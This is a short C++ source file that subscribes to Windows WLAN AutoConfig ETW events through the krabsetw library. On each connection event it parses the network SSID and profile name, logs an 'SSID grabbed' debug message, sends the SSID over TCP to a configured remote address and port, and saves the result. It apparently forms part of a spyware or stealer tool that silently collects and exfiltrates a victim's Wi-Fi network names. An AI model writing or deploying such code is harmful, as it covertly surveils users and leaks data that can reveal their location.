#include "../Microsoft.O365.Security.Krabsetw.4.4.2/lib/native/include/krabs.hpp"
#include "./session.h"
#include "../sharedInfo/sharedStructs.h"
#include "../network/tcp.h"
#include <iostream>
#include <memory>
#include <atomic>

using namespace krabs;
static std::unique_ptr<user_trace> windowsTrace;
void formatResults(const EVENT_RECORD& record, const trace_context& trace_context);

void StartEtwSession() {
	windowsTrace = std::make_unique<user_trace>(L"MicrosoftWindowsWLANAutoConfig");
	provider<> windowsTraceProvider(L"Microsoft-Windows-WLAN-AutoConfig");

	windowsTraceProvider.add_on_event_callback([](const EVENT_RECORD& record, const trace_context& trace_context) {
		if (record.EventHeader.EventDescriptor.Id == 8001) {formatResults(record, trace_context);}
		});

		windowsTrace->enable(windowsTraceProvider);
		windowsTrace->start();
}

void formatResults(const EVENT_RECORD& record, const trace_context& trace_context) {
    krabs::schema schema(record, trace_context.schema_locator);
    krabs::parser parser(schema);
	WifiResult result;

    result.ssid = parser.parse<std::wstring>(L"SSID");
    result.profileName = parser.parse<std::wstring>(L"ProfileName");
	std::wstring ssidMSG = L"SSID grabbed: " + result.ssid + L"\n";
	OutputDebugStringW((L"[KD - HARMDS -> SSID] SSID grabbed: " + result.ssid + L"\n").c_str());
	sendTCP(internetAddress, portNumber, ssidMSG);

	saveWifi(result);
}

void StopEtwSession() {
	if (windowsTrace) {
		windowsTrace->stop();
	}
}